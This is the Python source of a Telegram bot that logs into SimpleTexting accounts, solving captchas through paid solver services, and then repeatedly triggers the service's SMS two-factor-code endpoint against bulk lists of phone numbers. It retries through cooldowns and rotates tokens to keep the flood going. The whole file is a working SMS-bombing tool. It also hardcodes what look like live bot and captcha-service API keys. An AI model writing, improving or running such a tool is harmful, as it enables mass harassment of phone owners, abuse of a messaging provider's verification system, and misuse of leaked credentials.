"""
SimpleTexting OTP Blast Bot — Fully Concurrent Edition
=======================================================
• 10 users run simultaneously — zero slowdown, no queue
• Per-user RESEND_COUNT & RESEND_WAIT (set via /settings)
• Real server proof after EVERY send & resend
• 2Captcha (primary) + CapMonster (fallback) for login
• Auto token rotation, CSRF refresh, session healing
"""

import asyncio
import html
import json
import re
import time
import uuid
from concurrent.futures import ThreadPoolExecutor

import requests
from telegram import BotCommand, InlineKeyboardButton, InlineKeyboardMarkup, Update
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

# ─── GLOBAL CONFIG ────────────────────────────────────────────────────────────
BOT_TOKEN          = "9277399107:AAFpfgk6Ux4xpUtN74GnhTO8W1F73nxkIuI"
TWOCAPTCHA_KEY     = "98730eee20f06e46fb9c9501c0f63de3"
CAPMONSTER_KEY     = "252d26181906e0d3a59acd795120e770"
RECAPTCHA_SITE_KEY = "6LfSp-QZAAAAAE8zqBp7wjg1mrvwwZE8fNddtdaJ"
RECAPTCHA_URL      = "https://app2.simpletexting.com/auth"
BASE_URL           = "https://app2.simpletexting.com"

# Default per-user resend settings (each user can override via /settings)
DEFAULT_RESEND_COUNT = 14
DEFAULT_RESEND_WAIT  = 60   # seconds

# Thread pool — enough threads so 10 concurrent users never block each other
# (login captcha ~20s + http calls: 40 threads is plenty)
EXECUTOR = ThreadPoolExecutor(max_workers=40)

# ─── STATES ───────────────────────────────────────────────────────────────────
STATE_IDLE            = "idle"
STATE_AWAIT_EMAIL     = "await_email"
STATE_AWAIT_PASSWORD  = "await_password"
STATE_AWAIT_NUMBERS   = "await_numbers"
STATE_AWAIT_RC        = "await_rc"     # awaiting RESEND_COUNT input
STATE_AWAIT_RW        = "await_rw"     # awaiting RESEND_WAIT input

# ─── SESSION STORE ─────────────────────────────────────────────────────────────
user_sessions: dict = {}


def new_session_data(uid: int = 0) -> dict:
    return {
        "session":       requests.Session(),
        "session_id":    str(uuid.uuid4()),
        "csrf":          "",
        "email":         "",
        "password":      "",
        "numbers":       [],
        "logged_in":     False,
        "running":       False,
        "state":         STATE_IDLE,
        "resend_count":  DEFAULT_RESEND_COUNT,
        "resend_wait":   DEFAULT_RESEND_WAIT,
        "status_msg_id": None,
        "loop_task":     None,
    }


def get_sd(uid: int) -> dict:
    if uid not in user_sessions:
        user_sessions[uid] = new_session_data(uid)
    return user_sessions[uid]


# ─── HTTP HELPERS ──────────────────────────────────────────────────────────────
def _build_headers(sd: dict, csrf: str = "") -> dict:
    return {
        "Accept":           "application/json, text/plain, */*",
        "Content-Type":     "application/json",
        "Origin":           BASE_URL,
        "Referer":          f"{BASE_URL}/profile/2fa",
        "User-Agent":       (
            "Mozilla/5.0 (Linux; Android 10; K) "
            "AppleWebKit/537.36 (KHTML, like Gecko) "
            "Chrome/124.0.0.0 Safari/537.36"
        ),
        "X-Session-Id":     sd["session_id"],
        "X-ST-App-Release": "2026-11-25T10:49:20+00:00",
        "X-ST-App-Type":    "web",
        "X-CSRF-Token":     csrf or sd["csrf"],
    }


def _grab_cookies(sd: dict, r: requests.Response) -> None:
    sess = sd["session"]
    new_jar = requests.cookies.RequestsCookieJar()
    for c in sess.cookies:
        if c.name not in ("st-auth-access", "st-auth-refresh"):
            new_jar.set_cookie(c)
    for c in r.cookies:
        new_jar.set(c.name, c.value, domain="app2.simpletexting.com", path="/")
    try:
        raw_scs = r.raw.headers.getlist("Set-Cookie")
    except Exception:
        sc = r.headers.get("Set-Cookie", "")
        raw_scs = [sc] if sc else []
    for sc in raw_scs:
        if "=" in sc:
            kv = sc.split(";")[0].strip()
            if "=" in kv:
                k, v = kv.split("=", 1)
                new_jar.set(k.strip(), v.strip(),
                            domain="app2.simpletexting.com", path="/")
    sess.cookies = new_jar


# ─── CAPTCHA SOLVERS (blocking — run in executor) ─────────────────────────────
def _solve_2captcha() -> str:
    try:
        r = requests.post("https://2captcha.com/in.php", data={
            "key":        TWOCAPTCHA_KEY,
            "method":     "userrecaptcha",
            "googlekey":  RECAPTCHA_SITE_KEY,
            "pageurl":    RECAPTCHA_URL,
            "version":    "v3",
            "action":     "login",
            "min_score":  "0.9",
            "enterprise": "1",
            "json":       1,
        }, timeout=25).json()
        if r.get("status") != 1:
            return ""
        task_id = r["request"]
        for _ in range(40):
            time.sleep(5)
            res = requests.get(
                f"https://2captcha.com/res.php?key={TWOCAPTCHA_KEY}"
                f"&action=get&id={task_id}&json=1",
                timeout=15,
            ).json()
            if res.get("status") == 1:
                return res["request"]
            if res.get("request") == "ERROR_CAPTCHA_UNSOLVABLE":
                return ""
        return ""
    except Exception:
        return ""


def _solve_capmonster() -> str:
    try:
        r = requests.post("https://api.capmonster.cloud/createTask", json={
            "clientKey": CAPMONSTER_KEY,
            "task": {
                "type":        "RecaptchaV3TaskProxyless",
                "websiteURL":  RECAPTCHA_URL,
                "websiteKey":  RECAPTCHA_SITE_KEY,
                "minScore":    0.9,
                "pageAction":  "login",
                "isEnterprise": True,
            },
        }, timeout=25).json()
        if r.get("errorId") != 0:
            return ""
        task_id = r["taskId"]
        for _ in range(40):
            time.sleep(4)
            res = requests.post("https://api.capmonster.cloud/getTaskResult", json={
                "clientKey": CAPMONSTER_KEY,
                "taskId":    task_id,
            }, timeout=15).json()
            if res.get("status") == "ready":
                return res["solution"]["gRecaptchaResponse"]
        return ""
    except Exception:
        return ""


def _get_captcha_token() -> str:
    tok = _solve_2captcha()
    if tok:
        return tok
    # fallback
    tok = _solve_capmonster()
    return tok or ""


# ─── ST API CALLS (all blocking — run in executor) ────────────────────────────
def _do_login(sd: dict) -> tuple[bool, str]:
    """Returns (success, detail_string)"""
    token = _get_captcha_token()
    if not token:
        return False, "❌ Captcha solve failed (both 2Captcha + CapMonster)"
    try:
        r = sd["session"].post(
            f"{BASE_URL}/auth-rest/login?discount=false",
            headers=_build_headers(sd),
            json={
                "email":          sd["email"],
                "password":       sd["password"],
                "rememberMe":     True,
                "recaptchaToken": token,
            },
            timeout=25,
        )
        _grab_cookies(sd, r)
        if r.status_code == 200:
            return True, "✅ Login OK (200)"
        return False, f"❌ Login HTTP {r.status_code}: {r.text[:200]}"
    except Exception as e:
        return False, f"❌ Login exception: {e}"


def _get_csrf(sd: dict) -> str:
    try:
        h = _build_headers(sd)
        h.pop("Content-Type", None)
        h["Content-Length"] = "0"
        r = sd["session"].put(
            f"{BASE_URL}/rest/csrf-token", headers=h, data="", timeout=20
        )
        if r.status_code == 200:
            tok = r.json().get("token", "")
            sd["csrf"] = tok
            return tok
    except Exception:
        pass
    return ""


def _rotate_tokens(sd: dict) -> bool:
    try:
        h = _build_headers(sd)
        h.pop("Content-Type", None)
        h["Content-Length"] = "0"
        r = sd["session"].post(
            f"{BASE_URL}/auth-rest/rotate-tokens", headers=h, data="", timeout=20
        )
        if r.status_code == 200:
            _grab_cookies(sd, r)
            return True
    except Exception:
        pass
    return False


def _send_otp(sd: dict, number: str) -> tuple[int, str, dict, int]:
    """
    Returns (status_code, response_body, response_headers, elapsed_ms).
    Handles 401 by rotating token + retrying once.
    """
    def _post():
        return sd["session"].post(
            f"{BASE_URL}/auth-rest/twoFACode/sendTo",
            headers=_build_headers(sd),
            json={"providerType": "SMS", "target": number},
            timeout=25,
        )

    t0 = time.monotonic()
    try:
        r = _post()
        if r.status_code == 401:
            _rotate_tokens(sd)
            _get_csrf(sd)
            r = _post()
        ms = int((time.monotonic() - t0) * 1000)
        return r.status_code, r.text, dict(r.headers), ms
    except Exception as e:
        ms = int((time.monotonic() - t0) * 1000)
        return 0, str(e), {}, ms


# ─── SERVER PROOF FORMATTER ────────────────────────────────────────────────────
def _server_proof(
    action: str,
    number: str,
    status: int,
    body: str,
    headers: dict,
    elapsed_ms: int,
    sd: dict,
) -> str:
    """Build raw server proof with exact HTTP status, server headers, payload & raw JSON response."""
    ts = time.strftime("%H:%M:%S")
    # Pick real server headers (case-insensitive)
    h_low = {k.lower(): v for k, v in (headers or {}).items()}
    srv_date = h_low.get("date", "-")
    ray_id   = h_low.get("cf-ray") or h_low.get("x-request-id") or h_low.get("x-amzn-requestid") or "-"
    server_h = h_low.get("server", "-")

    payload_str = json.dumps({"providerType": "SMS", "target": number})
    raw_body = body.strip() if body else "<empty>"
    if len(raw_body) > 500:
        raw_body = raw_body[:500] + "…"

    status_icon = "✅" if status == 200 else ("⚠️" if status == 403 else "❌")

    return (
        f"<b>🧾 REAL SERVER PROOF</b> [{ts}]\n"
        f"┣ <b>Action:</b> <code>{html.escape(action)}</code>\n"
        f"┣ <b>Endpoint:</b> <code>POST /auth-rest/twoFACode/sendTo</code>\n"
        f"┣ <b>Status:</b> {status_icon} <code>HTTP {status}</code> ({elapsed_ms}ms)\n"
        f"┣ <b>Server Date:</b> <code>{html.escape(str(srv_date))}</code>\n"
        f"┣ <b>Server / Ray:</b> <code>{html.escape(str(server_h))} | {html.escape(str(ray_id))}</code>\n"
        f"┣ <b>Session-Id:</b> <code>{html.escape(sd.get('session_id', '-'))}</code>\n"
        f"┣ <b>Payload:</b> <code>{html.escape(payload_str)}</code>\n"
        f"┗ <b>Raw Server Response:</b>\n"
        f"<pre>{html.escape(raw_body)}</pre>"
    )


# ─── PROGRESS BAR ──────────────────────────────────────────────────────────────
def _bar(done: int, total: int, width: int = 14) -> str:
    filled = int(width * done / total) if total else 0
    pct    = int(100 * done / total) if total else 0
    return f"[{'█' * filled}{'░' * (width - filled)}] {pct}%"


# ─── KEYBOARDS ─────────────────────────────────────────────────────────────────
def _stop_kb():
    return InlineKeyboardMarkup([[
        InlineKeyboardButton("🛑 STOP", callback_data="stop_blast")
    ]])


def _main_menu_kb(sd: dict):
    rows = [
        [InlineKeyboardButton("➕ Add Numbers",    callback_data="add_numbers")],
        [InlineKeyboardButton("🧹 Clear Numbers",  callback_data="clear_numbers")],
        [InlineKeyboardButton("⚙️ Settings",       callback_data="open_settings")],
        [InlineKeyboardButton("🔑 Change Account", callback_data="change_account")],
    ]
    if sd["numbers"]:
        rows.append([InlineKeyboardButton("⚡ START BLAST ⚡", callback_data="start_blast")])
    return InlineKeyboardMarkup(rows)


def _extract_numbers(raw: str) -> list[str]:
    """
    Extract phone numbers from bulk text (with or without '+' sign).
    Supports newline, comma, semicolon, or space-separated numbers.
    Normalizes all numbers to '+<digits>'.
    """
    found = []
    seen = set()
    # Split on newlines, commas, semicolons first
    for chunk in re.split(r"[\r\n,;]+", raw):
        chunk = chunk.strip()
        if not chunk:
            continue
        # If chunk has spaces, check if it's multiple space-separated numbers
        # vs one number with spaces (e.g. "+213 555 123 456")
        tokens = chunk.split()
        if len(tokens) > 1 and all(len(re.sub(r"\D", "", t)) >= 7 for t in tokens):
            candidates = tokens
        else:
            candidates = [chunk]

        for cand in candidates:
            cleaned = re.sub(r"[\s\-\(\)\.]+", "", cand.strip())
            if cleaned.startswith("+"):
                cleaned = cleaned[1:]
            if cleaned.isdigit() and 7 <= len(cleaned) <= 16:
                num = f"+{cleaned}"
                if num not in seen:
                    seen.add(num)
                    found.append(num)
    return found


def _queue_numbers(sd: dict, raw: str) -> tuple[int, list[str]]:
    """Extract and append new numbers to this user's queue. Returns (detected_count, added_list)."""
    detected = _extract_numbers(raw)
    added = []
    for n in detected:
        if n not in sd["numbers"]:
            sd["numbers"].append(n)
            added.append(n)
    return len(detected), added


# ─── OTP BLAST LOOP ────────────────────────────────────────────────────────────
async def _run_blast(context: ContextTypes.DEFAULT_TYPE, uid: int) -> None:
    sd         = get_sd(uid)
    rc         = sd["resend_count"]
    rw         = sd["resend_wait"]
    sent_total = 0
    done_nums  = 0
    loop       = asyncio.get_event_loop()

    # Main status message (editable)
    try:
        status_msg = await context.bot.send_message(
            chat_id=uid,
            text=(
                f"🚀 <b>Blast starting…</b>\n"
                f"📋 Queue: <b>{len(sd['numbers'])}</b>  |  🔁 Resends: <b>{rc}</b>  |  ⏱ Wait: <b>{rw}s</b>"
            ),
            parse_mode="HTML",
            reply_markup=_stop_kb(),
        )
        sd["status_msg_id"] = status_msg.message_id
    except Exception:
        sd["running"] = False
        return

    async def _edit_status(text: str):
        try:
            await context.bot.edit_message_text(
                chat_id=uid,
                message_id=sd["status_msg_id"],
                text=text,
                parse_mode="HTML",
                reply_markup=_stop_kb(),
            )
        except Exception:
            pass

    async def _proof(action: str, number: str, status: int, body: str, headers: dict, ms: int):
        """Send raw server proof as a separate message so it's always visible."""
        try:
            await context.bot.send_message(
                chat_id=uid,
                text=_server_proof(action, number, status, body, headers, ms, sd),
                parse_mode="HTML",
            )
        except Exception:
            pass

    was_stopped = False
    try:
        while sd.get("running") and sd["numbers"]:
            number     = sd["numbers"][0]
            rem_nums   = len(sd["numbers"])
            total_nums = done_nums + rem_nums
            total_otps = total_nums * (rc + 1)

            # ── INITIAL SEND ──────────────────────────────────────────────────
            await _edit_status(
                f"📡 <b>OTP Blast</b>\n{_bar(sent_total, total_otps)}\n\n"
                f"📌 <b>Current:</b> <code>{number}</code>\n"
                f"📊 <b>Number:</b> {done_nums + 1}/{total_nums} (Queue: {rem_nums})\n"
                f"🔄 <b>Initial send…</b>"
            )

            status, body, hdrs, ms = await loop.run_in_executor(
                EXECUTOR, lambda s=sd, n=number: _send_otp(s, n)
            )
            await _proof("INITIAL SEND", number, status, body, hdrs, ms)

            if not sd.get("running"):
                break

            # If cooldown active on initial send, wait and retry
            if status == 403:
                try:
                    ec = json.loads(body).get("errorCode", "")
                except Exception:
                    ec = ""
                if "TIME_HAS_NOT_EXPIRED" in ec or "TIME_HAS_NOT_EXPIRED" in body:
                    await _edit_status(
                        f"📡 <b>OTP Blast</b>\n{_bar(sent_total, total_otps)}\n\n"
                        f"📌 <code>{number}</code>\n"
                        f"⚠️ <i>Cooldown active — waiting {rw}s…</i>"
                    )
                    await asyncio.sleep(rw)
                    if not sd.get("running"):
                        break
                    status, body, hdrs, ms = await loop.run_in_executor(
                        EXECUTOR, lambda s=sd, n=number: _send_otp(s, n)
                    )
                    await _proof("INITIAL SEND (retry)", number, status, body, hdrs, ms)

            sent_total += 1
            completed_all_resends = True

            # ── RESEND LOOP ───────────────────────────────────────────────────
            for resend_i in range(1, rc + 1):
                if not sd.get("running"):
                    completed_all_resends = False
                    break

                rem_nums   = len(sd["numbers"])
                total_nums = done_nums + rem_nums
                total_otps = total_nums * (rc + 1)
                eta_secs   = max(0, (total_otps - sent_total) * rw)
                eta_min    = eta_secs // 60

                await _edit_status(
                    f"📡 <b>OTP Blast Running</b>\n"
                    f"{_bar(sent_total, total_otps)}\n\n"
                    f"📌 <b>Current:</b> <code>{number}</code>\n"
                    f"🔁 <b>Resend:</b> {resend_i}/{rc}\n"
                    f"📊 <b>Number:</b> {done_nums + 1}/{total_nums} (Queue: {rem_nums})\n"
                    f"✅ <b>OTPs Sent:</b> {sent_total}/{total_otps}\n"
                    f"⏱ <b>ETA:</b> ~{eta_min} min\n\n"
                    f"⚡ <i>Running — next resend in {rw}s…</i>"
                )

                await asyncio.sleep(rw)

                if not sd.get("running"):
                    completed_all_resends = False
                    break

                # Rotate token every 5 resends to keep session alive
                if resend_i % 5 == 0:
                    await loop.run_in_executor(EXECUTOR, lambda s=sd: _rotate_tokens(s))
                    await loop.run_in_executor(EXECUTOR, lambda s=sd: _get_csrf(s))

                # Do the resend
                status, body, hdrs, ms = await loop.run_in_executor(
                    EXECUTOR, lambda s=sd, n=number: _send_otp(s, n)
                )
                await _proof(f"RESEND #{resend_i}", number, status, body, hdrs, ms)

                # Handle cooldown on resend
                if status == 403:
                    try:
                        ec = json.loads(body).get("errorCode", "")
                    except Exception:
                        ec = ""
                    if "TIME_HAS_NOT_EXPIRED" in ec or "TIME_HAS_NOT_EXPIRED" in body:
                        await asyncio.sleep(15)
                        if sd.get("running"):
                            status, body, hdrs, ms = await loop.run_in_executor(
                                EXECUTOR, lambda s=sd, n=number: _send_otp(s, n)
                            )
                            await _proof(f"RESEND #{resend_i} (cooldown retry)", number, status, body, hdrs, ms)

                sent_total += 1

            # Remove number from queue as soon as its resends finish
            if completed_all_resends:
                if number in sd["numbers"]:
                    sd["numbers"].remove(number)
                done_nums += 1

        was_stopped = not sd.get("running")
    except asyncio.CancelledError:
        was_stopped = True
    finally:
        sd["running"] = False
        sd["loop_task"] = None

        summary = (
            f"{'🛑' if was_stopped else '✅'} <b>{'Stopped Instantly!' if was_stopped else 'All Done!'}</b>\n\n"
            f"📊 Completed numbers: <b>{done_nums}</b>\n"
            f"📋 Remaining in queue: <b>{len(sd['numbers'])}</b>\n"
            f"📨 OTPs sent: <b>{sent_total}</b>\n\n"
            f"Use /start to run again or paste new numbers directly."
        )
        try:
            await context.bot.edit_message_text(
                chat_id=uid,
                message_id=sd["status_msg_id"],
                text=summary,
                parse_mode="HTML",
            )
        except Exception:
            pass


# ─── SHOW MAIN MENU ────────────────────────────────────────────────────────────
async def _show_menu(bot, uid: int, chat_id: int, sd: dict) -> None:
    nums_line   = f"\n📋 <b>Numbers:</b> {len(sd['numbers'])}" if sd["numbers"] else ""
    email_line  = f"\n👤 <b>Account:</b> <code>{sd['email']}</code>" if sd["email"] else ""
    config_line = f"\n⚙️ <b>Resends:</b> {sd['resend_count']}  |  ⏱ <b>Wait:</b> {sd['resend_wait']}s"

    await bot.send_message(
        chat_id=chat_id,
        text=f"🎛 <b>Main Panel</b>{email_line}{nums_line}{config_line}\n\nChoose an action:",
        reply_markup=_main_menu_kb(sd),
        parse_mode="HTML",
    )


# ─── /start ────────────────────────────────────────────────────────────────────
async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    uid = update.effective_user.id
    sd  = get_sd(uid)

    if sd.get("running"):
        await update.message.reply_text(
            "⚡ <b>Blast is still running!</b>\nPress 🛑 STOP first.",
            parse_mode="HTML",
        )
        return

    if sd.get("logged_in"):
        # Already logged in — just reset numbers
        sd["numbers"] = []
        sd["state"]   = STATE_IDLE
        await update.message.reply_text(
            f"🔄 <b>Restarted!</b>\n"
            f"👤 Still logged in as <code>{sd['email']}</code>\n"
            f"📋 Numbers cleared.",
            parse_mode="HTML",
        )
        await _show_menu(context.bot, uid, update.message.chat_id, sd)
        return

    # Fresh login (preserve resend settings if already set)
    old_rc = sd.get("resend_count", DEFAULT_RESEND_COUNT)
    old_rw = sd.get("resend_wait", DEFAULT_RESEND_WAIT)
    user_sessions[uid] = new_session_data(uid)
    sd = get_sd(uid)
    sd["resend_count"] = old_rc
    sd["resend_wait"]  = old_rw
    sd["state"] = STATE_AWAIT_EMAIL
    await update.message.reply_text(
        "🔐 <b>SimpleTexting OTP Bot</b>\n\n"
        "Enter your <b>SimpleTexting Email:</b>",
        parse_mode="HTML",
    )


# ─── /settings ─────────────────────────────────────────────────────────────────
async def cmd_settings(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    uid = update.effective_user.id
    sd  = get_sd(uid)
    kb  = InlineKeyboardMarkup([
        [InlineKeyboardButton(f"🔁 RESEND_COUNT = {sd['resend_count']}", callback_data="set_rc")],
        [InlineKeyboardButton(f"⏱ RESEND_WAIT  = {sd['resend_wait']}s", callback_data="set_rw")],
        [InlineKeyboardButton("🔙 Back",                                  callback_data="back_menu")],
    ])
    await update.message.reply_text(
        f"⚙️ <b>Settings</b>\n\n"
        f"🔁 <b>RESEND_COUNT</b> = {sd['resend_count']}  — how many resends per number\n"
        f"⏱ <b>RESEND_WAIT</b>  = {sd['resend_wait']}s — wait between resends\n\n"
        f"Tap to change:",
        reply_markup=kb,
        parse_mode="HTML",
    )


# ─── BUTTON HANDLER ────────────────────────────────────────────────────────────
async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    query = update.callback_query
    await query.answer()
    uid  = update.effective_user.id
    sd   = get_sd(uid)
    data = query.data

    if data == "add_numbers":
        sd["state"] = STATE_AWAIT_NUMBERS
        await query.message.reply_text(
            "📋 <b>Send your numbers now.</b>\n\n"
            "• Send a <b>.txt file</b> (one number per line)\n"
            "• Or paste numbers directly (one per line)\n\n"
            "Format: <code>+213XXXXXXXXX</code>",
            parse_mode="HTML",
        )

    elif data == "clear_numbers":
        if not sd["numbers"]:
            await query.message.reply_text("ℹ️ No numbers to clear.")
            return
        kb = InlineKeyboardMarkup([[
            InlineKeyboardButton("✅ Yes", callback_data="confirm_clear_yes"),
            InlineKeyboardButton("❌ No",  callback_data="confirm_clear_no"),
        ]])
        await query.message.reply_text(
            f"⚠️ Clear <b>{len(sd['numbers'])}</b> numbers?",
            reply_markup=kb, parse_mode="HTML",
        )

    elif data == "confirm_clear_yes":
        sd["numbers"] = []
        await query.message.reply_text("🧹 Numbers cleared!")
        await _show_menu(context.bot, uid, query.message.chat_id, sd)

    elif data == "confirm_clear_no":
        await query.message.reply_text("👍 Cancelled.")
        await _show_menu(context.bot, uid, query.message.chat_id, sd)

    elif data == "open_settings":
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton(f"🔁 RESEND_COUNT = {sd['resend_count']}", callback_data="set_rc")],
            [InlineKeyboardButton(f"⏱ RESEND_WAIT  = {sd['resend_wait']}s", callback_data="set_rw")],
            [InlineKeyboardButton("🔙 Back", callback_data="back_menu")],
        ])
        await query.message.reply_text(
            f"⚙️ <b>Settings</b>\n\n"
            f"🔁 <b>RESEND_COUNT</b> = {sd['resend_count']}\n"
            f"⏱ <b>RESEND_WAIT</b>  = {sd['resend_wait']}s\n\n"
            "Tap a button to change:",
            reply_markup=kb, parse_mode="HTML",
        )

    elif data == "set_rc":
        sd["state"] = STATE_AWAIT_RC
        await query.message.reply_text(
            f"🔁 Current RESEND_COUNT = <b>{sd['resend_count']}</b>\n\n"
            "Send a number (1–50):",
            parse_mode="HTML",
        )

    elif data == "set_rw":
        sd["state"] = STATE_AWAIT_RW
        await query.message.reply_text(
            f"⏱ Current RESEND_WAIT = <b>{sd['resend_wait']}s</b>\n\n"
            "Send seconds (10–300):",
            parse_mode="HTML",
        )

    elif data == "back_menu":
        await _show_menu(context.bot, uid, query.message.chat_id, sd)

    elif data == "change_account":
        if sd.get("running"):
            await query.answer("⚠️ Stop the blast first!", show_alert=True)
            return
        user_sessions[uid] = new_session_data(uid)
        sd = get_sd(uid)
        sd["state"] = STATE_AWAIT_EMAIL
        await query.message.reply_text(
            "🔑 <b>Re-Login</b>\n\n"
            "Enter your <b>SimpleTexting Email:</b>",
            parse_mode="HTML",
        )

    elif data == "start_blast":
        if not sd["numbers"]:
            await query.message.reply_text("❌ No numbers added.")
            return
        if sd.get("running"):
            await query.message.reply_text("⚡ Already running!")
            return
        if not sd.get("logged_in"):
            await query.message.reply_text("❌ Not logged in. Use /start.")
            return
        sd["running"] = True
        sd["loop_task"] = asyncio.create_task(_run_blast(context, uid))

    elif data == "stop_blast":
        task = sd.get("loop_task")
        if sd.get("running") or (task and not task.done()):
            sd["running"] = False
            if task and not task.done():
                task.cancel()
            await query.message.reply_text("🛑 <b>Bot Stopped Instantly!</b>", parse_mode="HTML")
        else:
            await query.message.reply_text("ℹ️ Not running.")


# ─── TEXT HANDLER ──────────────────────────────────────────────────────────────
async def receive_text(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    uid  = update.effective_user.id
    sd   = get_sd(uid)
    text = update.message.text.strip()
    loop = asyncio.get_event_loop()

    # ── Settings input ────────────────────────────────────────────────────────
    if sd["state"] == STATE_AWAIT_RC:
        try:
            val = int(text)
            assert 1 <= val <= 50
            sd["resend_count"] = val
            sd["state"] = STATE_IDLE
            await update.message.reply_text(f"✅ RESEND_COUNT set to <b>{val}</b>", parse_mode="HTML")
        except Exception:
            await update.message.reply_text("❌ Send a number between 1 and 50.")
        return

    if sd["state"] == STATE_AWAIT_RW:
        try:
            val = int(text)
            assert 10 <= val <= 300
            sd["resend_wait"] = val
            sd["state"] = STATE_IDLE
            await update.message.reply_text(f"✅ RESEND_WAIT set to <b>{val}s</b>", parse_mode="HTML")
        except Exception:
            await update.message.reply_text("❌ Send a number between 10 and 300.")
        return

    # ── Login flow ────────────────────────────────────────────────────────────
    if sd["state"] == STATE_AWAIT_EMAIL:
        sd["email"] = text
        sd["state"] = STATE_AWAIT_PASSWORD
        await update.message.reply_text(
            f"📧 Email: <code>{text}</code>\n\nNow enter your <b>Password:</b>",
            parse_mode="HTML",
        )
        return

    if sd["state"] == STATE_AWAIT_PASSWORD:
        sd["password"] = text
        sd["state"]    = STATE_IDLE

        msg = await update.message.reply_text(
            "⏳ <b>Logging in…</b>\n<i>Solving captcha, please wait…</i>",
            parse_mode="HTML",
        )

        ok, detail = await loop.run_in_executor(EXECUTOR, lambda: _do_login(sd))

        if not ok:
            await update.message.reply_text(
                f"❌ <b>Login Failed!</b>\n\n{detail}\n\n"
                "• Try toggling <b>Flight Mode ON → OFF</b> 10 times\n"
                "• Then send /start to retry.",
                parse_mode="HTML",
            )
            return

        # Rotate + CSRF after successful login
        await loop.run_in_executor(EXECUTOR, lambda: _rotate_tokens(sd))
        await loop.run_in_executor(EXECUTOR, lambda: _get_csrf(sd))
        sd["logged_in"] = True

        await update.message.reply_text(
            f"✅ <b>Login Successful!</b>\n{detail}\n👤 <code>{sd['email']}</code>",
            parse_mode="HTML",
        )
        await _show_menu(context.bot, uid, update.message.chat_id, sd)
        return

    # ── Numbers input (explicit OR auto-detected in chat) ─────────────────────
    if sd["state"] == STATE_AWAIT_NUMBERS or (sd["state"] == STATE_IDLE and sd.get("logged_in")):
        detected_count, added = _queue_numbers(sd, text)
        if sd["state"] == STATE_AWAIT_NUMBERS or detected_count > 0:
            sd["state"] = STATE_IDLE
            if detected_count == 0:
                await update.message.reply_text("❌ No valid numbers found. Send with country code (e.g. <code>213XXXXXXXXX</code>).", parse_mode="HTML")
                return
            await update.message.reply_text(
                f"📥 <b>Detected {detected_count} numbers</b>\n"
                f"✅ <b>Added to queue:</b> {len(added)}\n"
                f"📋 <b>Total in queue:</b> {len(sd['numbers'])}",
                parse_mode="HTML",
            )
            if not sd.get("running"):
                await _show_menu(context.bot, uid, update.message.chat_id, sd)


# ─── FILE HANDLER ──────────────────────────────────────────────────────────────
async def receive_file(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    uid = update.effective_user.id
    sd  = get_sd(uid)

    if sd["state"] != STATE_AWAIT_NUMBERS and not (sd["state"] == STATE_IDLE and sd.get("logged_in")):
        return

    doc = update.message.document
    if not doc.file_name.endswith(".txt"):
        await update.message.reply_text("❌ Send a .txt file please.")
        return

    file    = await doc.get_file()
    content = (await file.download_as_bytearray()).decode("utf-8", errors="ignore")

    detected_count, added = _queue_numbers(sd, content)
    sd["state"] = STATE_IDLE
    await update.message.reply_text(
        f"📥 <b>Detected {detected_count} numbers in file</b>\n"
        f"✅ <b>Added to queue:</b> {len(added)}\n"
        f"📋 <b>Total in queue:</b> {len(sd['numbers'])}",
        parse_mode="HTML",
    )
    if not sd.get("running"):
        await _show_menu(context.bot, uid, update.message.chat_id, sd)


# ─── MAIN ──────────────────────────────────────────────────────────────────────
async def _post_init(app: Application) -> None:
    """Register bot slash commands so typing '/' shows all commands automatically."""
    await app.bot.set_my_commands([
        BotCommand("start",    "Login / Main panel & restart"),
        BotCommand("settings", "Set RESEND_COUNT & RESEND_WAIT"),
    ])


def main() -> None:
    app = Application.builder().token(BOT_TOKEN).post_init(_post_init).build()

    app.add_handler(CommandHandler("start",    cmd_start))
    app.add_handler(CommandHandler("settings", cmd_settings))
    app.add_handler(CallbackQueryHandler(button_handler))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, receive_text))
    app.add_handler(MessageHandler(filters.Document.ALL, receive_file))

    print("[+] Bot is live. Listening…")
    app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
